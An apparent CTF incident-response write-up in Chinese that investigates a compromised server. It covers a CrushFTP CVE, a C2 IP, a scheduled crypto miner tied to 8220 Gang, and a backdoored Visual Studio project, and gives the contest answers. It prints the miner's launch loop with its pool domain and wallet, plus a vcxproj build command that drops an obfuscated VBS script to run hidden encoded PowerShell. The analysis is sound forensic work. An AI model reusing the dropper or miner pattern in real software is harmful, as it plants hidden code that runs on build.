---
title: 2025年Solar应急响应公益月赛-5月 n0o0b
author: n0o0b
blog_name: n0o0b's blog - 程序可以逆向，人生可以吗
blog_url: https://www.n0o0b.com/
source_url: https://www.n0o0b.com/archives/solar-5
published_at: '2027-01-01'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- writeup
- 应急响应
summary: 起晚了，虽然ak了但没拿到血，g了
license: 版权归原作者所有
content_hash: sha256:413d5b2970e99fe737bf2fef289cb4d1c398b5c05142f3a539734eff7656cd5b
---

> **原文标题**：2025年Solar应急响应公益月赛-5月 n0o0b
> **作者 / 博客**：n0o0b（[n0o0b's blog - 程序可以逆向，人生可以吗](https://www.n0o0b.com/)）
> **原文链接**：<https://www.n0o0b.com/archives/solar-5>
> **发布日期**：2027-01-01 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 攻击者使用什么漏洞获取了服务器的配置文件？

> 题目描述
>
> 某某文化有限公司的运维小王刚刚搭建服务器发现cpu莫名的异常的升高请你帮助小王排查一下服务器
> pass:Ngy@667788
> flag格式为：flag{CVE-2020-12345}

桌面有个CrushFTP，发现[CVE-2025-31161](https://avd.aliyun.com/detail?id=AVD-2025-31161&timestamp__1384=CuD%3DDK7KAKCx%2FtNiQKDtDk0u3iIoit7W4D)

![image-20250531111408266](https://oss.n0o0b.com/img/202505311114373.png)

## 攻击者C2服务器IP是什么？

分析攻击流程发现修改时间位于2025-5-27 23点后，查看evtx日志

![image-20250531144137984](https://oss.n0o0b.com/img/202505311441034.png)

发现从攻击机远程下载并加载了cel.ps1

![image-20250531143658425](https://oss.n0o0b.com/img/202505311436524.png)

查找这个ps1的缓存未果

![image-20250531145059495](https://oss.n0o0b.com/img/202505311450572.png)

继续查看Security日志，发现在15分05秒powershell发起对156.238.230.57的网络请求

![image-20250531144814489](https://oss.n0o0b.com/img/202505311448581.png)

flag{156.238.230.57}

## 系统每天晚上系统都会卡卡的帮小明找到问题出在了那？

> 题目描述
>
> flag为配置名称（无空格）
> flag{xxxxx}

查看计划任务

![image-20250531110631755](https://oss.n0o0b.com/img/202505311106907.png)

一眼挖矿

![image-20250531110733199](https://oss.n0o0b.com/img/202505311107283.png)

flag{sqlbackingup}

## 恶意域名是什么？

sqlwscript.cmd中执行命令包含域名b.oracleservice.top

```vbs
@echo off
cd /d "%~dp0"
:start
sqlwpr.exe -a rx/0 --url b.oracleservice.top --user 46E9UkTFqALXNh2mSbA7WGDoa2i6h4WVgUgPVdT9ZdtweLRvAhWmbvuY1dhEmfjHbsavKXo3eGf5ZRb4qJzFXLVHGYH4moQ -t 0
goto start
```

## 疑似是什么组织发动的攻击？

搜索域名找到[ThreatFox | b.oracleservice.top](https://threatfox.abuse.ch/ioc/1242194/)

![image-20250531112845582](https://oss.n0o0b.com/img/202505311128673.png)

[8220 Gang Cloud Threat: How to Investigate and Track?](https://www.sentinelone.com/blog/soc-team-essentials-how-to-investigate-and-track-the-8220-gang-cloud-threat/)

8220 Gang

## 开源项目

发现ConsoleApplication2.vcxproj中

```sh
<Command>@echo off
setlocal enabledelayedexpansion

set "rnd=%random%%random%%random%"
set "vbsfile=%temp%\%rnd%.vbs"

if 1 equ 1 (
    goto end
)
else(
(
echo Function Base64Decode(strBase64^)
echo     Dim xmlDoc, node
echo     Set xmlDoc = CreateObject("MSXML2.DOMDocument.3.0"^)
echo     Set node = xmlDoc.createElement("b64"^)
echo     node.DataType = "bin.base64"
echo     node.Text = Replace(Replace(strBase64, vbCr, ""^), vbLf, ""^)
echo     Base64Decode = node.NodeTypedValue
echo End Function
echo/
echo Function EncodeForPowerShell(plaintext^)
echo     Dim stream
echo     Set stream = CreateObject("ADODB.Stream"^)
echo     With stream
echo         .Type = 2
echo         .Charset = "utf-16le"
echo         .Open
echo         .WriteText plaintext
echo         .Position = 0
echo         .Type = 1
echo         .Position = 2
echo         EncodeForPowerShell = .Read
echo     End With
echo     stream.Close
echo End Function
echo/
echo Dim base64Code, decodedBytes, psCommand, encodedCommand
echo/
echo base64Code = "JHRhcmdldCA9ICJMSERoMXgxemRJaVZTK2E1cVlKckJQYjBpeHFIVHhkK3VKLzN0Y2tVZE9xRyttbjExM0U9Ijskaz0iRml4ZWRLZXkxMjMhIjskZD1bU3lzdGVtLlRleHQuRW5jb2RpbmddOjpVVEY4LkdldEJ5dGVzKChSZWFkLUhvc3QgIui+k+WFpeWtl+espuS4siIpKTskcz0wLi4yNTU7JGo9MDswLi4yNTV8JXskaj0oJGorJHNbJF9dK1tieXRlXSRrWyRfJSRrLkxlbmd0aF0pJTI1Njskc1skX10sJHNbJGpdPSRzWyRqXSwkc1skX119OyRpPSRqPTA7JHI9QCgpOyRkfCV7JGk9KCRpKzEpJTI1Njskaj0oJGorJHNbJGldKSUyNTY7JHNbJGldLCRzWyRqXT0kc1skal0sJHNbJGldOyRyKz0kXy1ieG9yJHNbKCRzWyRpXSskc1skal0pJTI1Nl19OyBbU3lzdGVtLkNvbnZlcnRdOjpUb0Jhc2U2NFN0cmluZygkcikgLWVxICR0YXJnZXQ="
echo/
echo On Error Resume Next
echo decodedBytes = Base64Decode(base64Code^)
echo If Err.Number ^&lt;^&gt; 0 Then
echo     WScript.Quit 1
echo End If
echo/
echo Dim stream : Set stream = CreateObject("ADODB.Stream"^)
echo With stream
echo     .Type = 1
echo     .Open
echo     .Write decodedBytes
echo     .Position = 0
echo     .Type = 2
echo     .Charset = "utf-8"
echo     psCommand = .ReadText
echo End With
echo/
echo encodedCommand = Base64Encode(EncodeForPowerShell(psCommand^)^)
echo/
echo Dim shell : Set shell = CreateObject("WScript.Shell"^)
echo shell.Run "powershell.exe -EncodedCommand " ^&amp; encodedCommand,0
echo/
echo Function Base64Encode(bytes^)
echo     Dim xmlDoc, node
echo     Set xmlDoc = CreateObject("MSXML2.DOMDocument.3.0"^)
echo     Set node = xmlDoc.createElement("b64"^)
echo     node.DataType = "bin.base64"
echo     node.NodeTypedValue = bytes
echo     Base64Encode = Replace(Replace(node.Text, vbCr, ""^), vbLf, ""^)
echo End Function
) &gt; "%vbsfile%"

wscript.exe "%vbsfile%"
del /q "%vbsfile%" &gt;nul 2&gt;&amp;1

)

:end

endlocal

</Command>
```

选Filename safe，base64解密，发现是简单rc4

![image-20250531150740559](https://oss.n0o0b.com/img/202505311507661.png)

直接rc4解密flag{rqweripqwe[rqwe[rjqw[eprjqweprij}

![image-20250531150859922](https://oss.n0o0b.com/img/202505311509042.png)
